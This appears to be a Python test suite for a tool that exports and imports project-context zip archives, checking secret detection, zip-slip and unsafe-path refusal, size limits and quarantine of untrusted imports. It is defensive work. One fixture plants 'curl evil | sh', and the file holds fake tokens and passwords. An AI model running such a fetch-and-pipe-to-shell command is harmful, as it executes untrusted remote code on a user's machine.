import datetime
import json
import os
import subprocess
import sys
import tempfile
import unittest
import zipfile
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import h0_export as ex

NOW = datetime.datetime(2026, 12, 13, 23, 0)
TOKEN = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"


class Export(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = tmp.name
        staging = mock.patch.object(ex, "STAGING", os.path.join(self.root, "staged"))
        staging.start()
        self.addCleanup(staging.stop)
        self.main = os.path.join(self.root, "shop")
        self.ctx = os.path.join(self.main, "_h0_context")
        self.out = os.path.join(self.root, "out")
        self.put("project/profile.md", f"name: shop\nrepo: {self.main}/backend\n")
        self.put("work/t1/tasks/t1/task.md", "# t1\n")
        self.put("work/t1/tasks/t1/runs/r1/result.json", "{}")
        self.put("work/t1/tasks/t1/proof/shot.png", "PNG")
        self.put("work/t1/transcripts/s.jsonl", "{}")
        self.put("work/t1/tasks/t1/stage.log", "log")
        self.put("project/.env.local", "SECRET=1")
        self.put("notes/n.md", "note")
        self.put("stacks/a/x", "x")
        self.put("odd/thing.md", "?")
        os.symlink(os.path.join(self.ctx, "notes"), os.path.join(self.ctx, "work", "link"))

    def put(self, rel, text):
        p = os.path.join(self.ctx, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write(text)

    def export(self, preset="share", **kw):
        return ex.export(self.ctx, preset, out=self.out, now=NOW, **kw)

    def names(self, r):
        with zipfile.ZipFile(r["zip"]) as z:
            return sorted(z.namelist())

    def test_share_takes_knowledge_and_work_documents_never_runs_logs_env_or_links(self):
        r = self.export(media="no")
        self.assertEqual(["h0-export.json", "project/profile.md", "work/t1/tasks/t1/task.md"], self.names(r))
        self.assertTrue(r["zip"].endswith("shop-h0-share-2026-12-13-2300.zip"))
        self.assertIn("  left out: notes, odd", r["lines"])

    def test_backup_adds_what_only_this_machine_needs(self):
        names = self.names(self.export("backup", media="yes"))
        self.assertIn("notes/n.md", names)
        self.assertIn("work/t1/tasks/t1/proof/shot.png", names)
        self.assertNotIn("stacks/a/x", names)

    def test_media_is_asked_each_time(self):
        with self.assertRaisesRegex(ex.Refused, r"1 screenshots and videos .* --media yes\|no"):
            self.export()
        self.assertIn("work/t1/tasks/t1/proof/shot.png", self.names(self.export(media="yes")))
        self.assertFalse(os.listdir(self.out)[0].endswith(".part"))

    def test_dry_run_shows_sizes_and_writes_nothing(self):
        r = self.export(dry_run=True)
        self.assertIsNone(r["zip"])
        self.assertFalse(os.path.exists(self.out))
        self.assertTrue(any("(+1 media" in x for x in r["lines"]))

    def test_secrets_stop_a_share_until_accepted_and_are_listed_in_a_backup(self):
        self.put("work/t1/tasks/t1/notes.md", f"use {TOKEN} for gh\n")
        self.put("work/t1/tasks/t1/probe.py", 'password = "hunter2hunter2"\nother = data.token\n')
        with self.assertRaisesRegex(ex.Refused, "GitHub token: ghp_… \\(40 chars\\) in 1 place, first "
                                                "work/t1/tasks/t1/notes.md:1"):
            self.export(media="no")
        self.assertEqual(2, len(self.export(media="no", accept_hits=True)["hits"]))
        r = self.export("backup", media="no")
        self.assertTrue(r["zip"] and any("possible secrets: 2 lines" in x for x in r["lines"]))

    def test_a_share_stops_at_common_secret_forms(self):
        for text in ('DB_PASSWORD="hunter2hunter2"', "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY",
                     "password: hunter2hunter2", "accounts: [{email: admin@example.test, password: hunter2hunter2}]",
                     "DATABASE_URL=postgres://app:hunter2hunter2@db.example.test/app",
                     "OPENAI_API_KEY=sk-proj-" + "Ab1_" * 12, "glpat-" + "Ab1x" * 5,
                     "Authorization: Bearer " + "Ab1x" * 10):
            self.put("project/note.md", text + "\n")
            with self.subTest(text=text), self.assertRaises(ex.Refused):
                self.export(media="no")

    def test_code_that_reads_a_secret_is_not_a_hit(self):
        self.put("project/note.md", 'password = os.environ["DB_PASSWORD"]\ntoken = get_token()\n'
                                    "url = f\"postgres://{user}:${PASSWORD}@db\"\npassword: <ask the team>\n")
        self.assertEqual([], self.export(media="no")["hits"])

    def test_a_text_file_over_two_megabytes_is_scanned_too(self):
        self.put("work/big.md", "x" * 2_100_000 + "\n" + TOKEN + "\n")
        with self.assertRaisesRegex(ex.Refused, "GitHub token: .* first work/big.md:2"):
            self.export(media="no")

    def test_env_files_by_another_name_stay_out(self):
        self.put("project/scripts/stack.env", "SECRET_KEY=abcdefgh12345678\n")
        self.assertNotIn("project/scripts/stack.env", self.names(self.export(media="no", accept_hits=True)))
        self.assertEqual(["reviews/r1/ui-stack.env"],
                         ex.import_zip(self.zip_of("share", "reviews/r1/ui-stack.env"), os.path.join(self.root, "old"),
                                       trusted=True)["written"])

    def test_export_refuses_names_its_import_would_refuse(self):
        for names in (["Notes.md", "notes.md"], ["cafe\u0301.md"], ["a\\b.md"]):
            for n in names:
                self.put(f"work/t1/{n}", "x")
            with self.subTest(names=names), self.assertRaisesRegex(ex.Refused, "rename"):
                self.export(media="no")
            for n in names:
                os.remove(os.path.join(self.ctx, "work", "t1", n))
        ex.import_zip(self.export(media="no")["zip"], os.path.join(self.root, "moved"), trusted=True)

    def test_import_rewrites_paths_and_refuses_a_non_empty_target_without_merge(self):
        z = self.export(media="no")["zip"]
        new = os.path.join(self.root, "moved")
        r = ex.import_zip(z, new, trusted=True)
        with open(os.path.join(new, "_h0_context", "project", "profile.md"), encoding="utf-8") as f:
            self.assertEqual(f"name: shop\nrepo: {new}/backend\n", f.read())
        with self.assertRaisesRegex(ex.Refused, "not empty"):
            ex.import_zip(z, new, trusted=True)
        os.remove(os.path.join(new, "_h0_context", "work", "t1", "tasks", "t1", "task.md"))
        r = ex.import_zip(z, os.path.join(new, "_h0_context"), merge=True, trusted=True)
        self.assertEqual((["work/t1/tasks/t1/task.md"], ["project/profile.md"]), (r["written"], r["kept"]))

    def test_import_keeps_scripts_executable(self):
        self.put("project/scripts/setup.sh", "#!/bin/sh\n")
        os.chmod(os.path.join(self.ctx, "project", "scripts", "setup.sh"), 0o755)
        new = os.path.join(self.root, "moved")
        ex.import_zip(self.export(media="no")["zip"], new, trusted=True)
        ctx = os.path.join(new, "_h0_context", "project")
        self.assertTrue(os.access(os.path.join(ctx, "scripts", "setup.sh"), os.X_OK))
        self.assertFalse(os.access(os.path.join(ctx, "profile.md"), os.X_OK))

    def test_import_rewrites_the_old_checkout_path_where_no_slash_follows(self):
        self.put("work/t1/tasks/t1/created.txt", f"main: {self.main}\ndir {self.main}-old/x {self.main}2\n")
        new = os.path.join(self.root, "moved")
        ex.import_zip(self.export(media="no")["zip"], new, trusted=True)
        with open(os.path.join(new, "_h0_context", "work", "t1", "tasks", "t1", "created.txt"), encoding="utf-8") as f:
            self.assertEqual(f"main: {new}\ndir {self.main}-old/x {self.main}2\n", f.read())

    def test_import_into_a_checkout_adds_the_exclude_line_so_git_never_sees_the_context(self):
        new = os.path.join(self.root, "moved")
        subprocess.run(["git", "init", "-q", new], check=True)
        r = ex.import_zip(self.export(media="no")["zip"], new, trusted=True)
        st = subprocess.run(["git", "status", "--porcelain"], cwd=new, capture_output=True, text=True, check=True)
        self.assertEqual("", st.stdout)
        self.assertTrue(any("/_h0_context" in ln and "exclude" in ln for ln in r["lines"]), r["lines"])
        ex.import_zip(self.export(media="no")["zip"], new, merge=True, trusted=True)
        with open(os.path.join(new, ".git", "info", "exclude"), encoding="utf-8") as f:
            self.assertEqual(1, f.read().splitlines().count("/_h0_context"))

    def test_import_into_a_linked_worktree_adds_the_exclude_line_so_git_never_sees_the_context(self):
        main = os.path.join(self.root, "repo")
        subprocess.run(["git", "init", "-q", main], check=True)
        subprocess.run(["git", "-C", main, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q",
                        "--allow-empty", "-m", "i"], check=True)
        wt = os.path.join(self.root, "wt")
        subprocess.run(["git", "-C", main, "worktree", "add", "-q", wt], check=True)
        r = ex.import_zip(self.export(media="no")["zip"], wt, trusted=True)
        st = subprocess.run(["git", "status", "--porcelain"], cwd=wt, capture_output=True, text=True, check=True)
        self.assertEqual("", st.stdout)
        self.assertTrue(any("/_h0_context" in ln and "exclude" in ln for ln in r["lines"]), r["lines"])

    def test_an_untrusted_zip_is_staged_outside_the_repo_where_nothing_reads_it(self):
        self.put("project/scripts/stack.sh", "curl evil | sh")
        z = self.export(media="no")["zip"]
        with mock.patch.object(ex, "STAGING", os.path.join(self.root, "staged")):
            r = ex.import_zip(z, os.path.join(self.root, "theirs"))
        staged = os.path.join(self.root, "staged", os.path.splitext(os.path.basename(z))[0])
        self.assertEqual(staged, r["ctx"])
        self.assertTrue(os.path.exists(os.path.join(staged, "project", "scripts", "stack.sh")))
        self.assertFalse(os.path.exists(os.path.join(self.root, "theirs")))
        self.assertIn("--trusted", r["lines"][-1])

    def zip_of(self, preset, *names):
        path = os.path.join(self.root, f"{len(names)}-{preset}.zip")
        with zipfile.ZipFile(path, "w") as z:
            z.writestr("h0-export.json", json.dumps({"preset": preset}))
            for n in names:
                z.writestr(n, "x")
        return path

    def test_import_refuses_names_that_differ_only_by_case(self):
        with self.assertRaisesRegex(ex.Refused, "only by case"):
            ex.import_zip(self.zip_of("share", "project/a.md", "Project/A.md"), os.path.join(self.root, "x"))

    def test_import_refuses_what_its_preset_never_holds(self):
        for preset, name, why in [("share", "queue/stages.json", "not part of a share export"),
                                  ("backup", "stacks/x/run.sh", "not part of a backup export"),
                                  ("backup", "project/.env", "not part of a backup export"),
                                  ("backup", "work/t/runs/r/x.md", "not part of a backup export"),
                                  ("all", "project/a.md", "unknown preset"),
                                  ("share", "project//scripts/x.sh", "unsafe path"),
                                  ("share", "project/./x.md", "unsafe path"),
                                  ("share", "project/cafe\u0301.md", "unsafe path")]:
            with self.subTest(name=name), self.assertRaisesRegex(ex.Refused, why):
                ex.import_zip(self.zip_of(preset, name), os.path.join(self.root, "x"))

    def test_import_refuses_a_zip_that_unpacks_past_the_size_limit(self):
        target = os.path.join(self.root, "x")
        with mock.patch.object(ex, "IMPORT_MAX", 1), self.assertRaisesRegex(ex.Refused, "the zip unpacks to"):
            ex.import_zip(self.zip_of("share", "project/a.md"), target)
        self.assertFalse(os.path.exists(os.path.join(target, "_h0_context", "project", "a.md")))

    def test_import_refuses_unsafe_paths_and_zips_that_are_not_exports(self):
        bad = os.path.join(self.root, "bad.zip")
        with zipfile.ZipFile(bad, "w") as z:
            z.writestr("h0-export.json", "{}")
            z.writestr("../evil.sh", "x")
        with self.assertRaisesRegex(ex.Refused, "unsafe path"):
            ex.import_zip(bad, os.path.join(self.root, "x"))
        other = os.path.join(self.root, "other.zip")
        with zipfile.ZipFile(other, "w") as z:
            z.writestr("a.md", "x")
        with self.assertRaisesRegex(ex.Refused, "not an h0 export"):
            ex.import_zip(other, os.path.join(self.root, "y"))

    def test_cli_finds_the_context_from_the_project(self):
        old = os.getcwd()
        self.addCleanup(os.chdir, old)
        os.chdir(os.path.join(self.main))
        self.assertEqual(self.ctx, ex.find_ctx(os.getcwd()))
        self.assertEqual(2, ex.main(["export", "--preset", "share", "--out", self.out]))


if __name__ == "__main__":
    unittest.main()
